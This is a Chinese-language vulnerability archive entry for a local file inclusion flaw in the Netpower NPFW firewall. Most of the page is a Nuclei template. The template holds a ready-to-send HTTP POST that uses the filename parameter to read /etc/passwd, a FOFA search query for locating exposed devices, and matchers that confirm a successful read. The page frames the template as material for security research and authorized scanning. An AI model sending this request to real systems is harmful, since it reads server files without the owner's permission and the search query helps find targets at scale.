---
title: 'netpower-npfw-lfi: Netpower NPFW - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Netpower NPFW
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/netpower-npfw-lfi.yaml
biupoc_url: https://poc.biu.life/ti/hPXqCwv1yN1sf0sbzs1fAUcVmJKFGiMpXTYFfzKi7h_0SAsM-gEI3ToalTUg6-4ytaIz9zAp4aSmYN0AvEkRaMWQmedNneJaRfs
references:
- https://s4e.io/tools/netpower-npfw-firewall-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://github.com/projectdiscovery/nuclei-templates/releases
---

# netpower-npfw-lfi: Netpower NPFW - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hPXqCwv1yN1sf0sbzs1fAUcVmJKFGiMpXTYFfzKi7h_0SAsM-gEI3ToalTUg6-4ytaIz9zAp4aSmYN0AvEkRaMWQmedNneJaRfs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Netpower NPFW
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Netpower NPFW firewall has an arbitrary file read vulnerability. Due to insufficient code filtering, it can read any file on the server

## PoC

```yaml
id: netpower-npfw-lfi

info:
  name: Netpower NPFW - Local File Inclusion
  author: ritikchaddha
  severity: high
  description: |
    Netpower NPFW firewall has an arbitrary file read vulnerability. Due to insufficient code filtering, it can read any file on the server
  reference:
    - https://forum.butian.net/article/241
  metadata:
    max-request: 1
    fofa-query: '"Netpower" && "/direct"'
  tags: netpower,npfw,lfi,vuln

http:
  - raw:
      - |
        POST /direct/polling/CommandsPolling.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        command=ping&filename=%2Fetc%2Fpasswd&cmdParam=

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: word
        part: body
        words:
          - '{"type":"event"'
          - 'dealing'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b13baa719e5363856e0f6e3962c8534417ecc30acef70ac1b208e5e54015008602210098220b2a211334a2f841d2ba30a7426d4f661cb07364fee01725b876f33292d7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netpower-npfw-lfi-netpower-npfw-local-file-inclusion.yaml`](../../pocs/2025/2025_netpower-npfw-lfi-netpower-npfw-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/netpower-npfw-lfi.yaml
- https://s4e.io/tools/netpower-npfw-firewall-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://github.com/projectdiscovery/nuclei-templates/releases
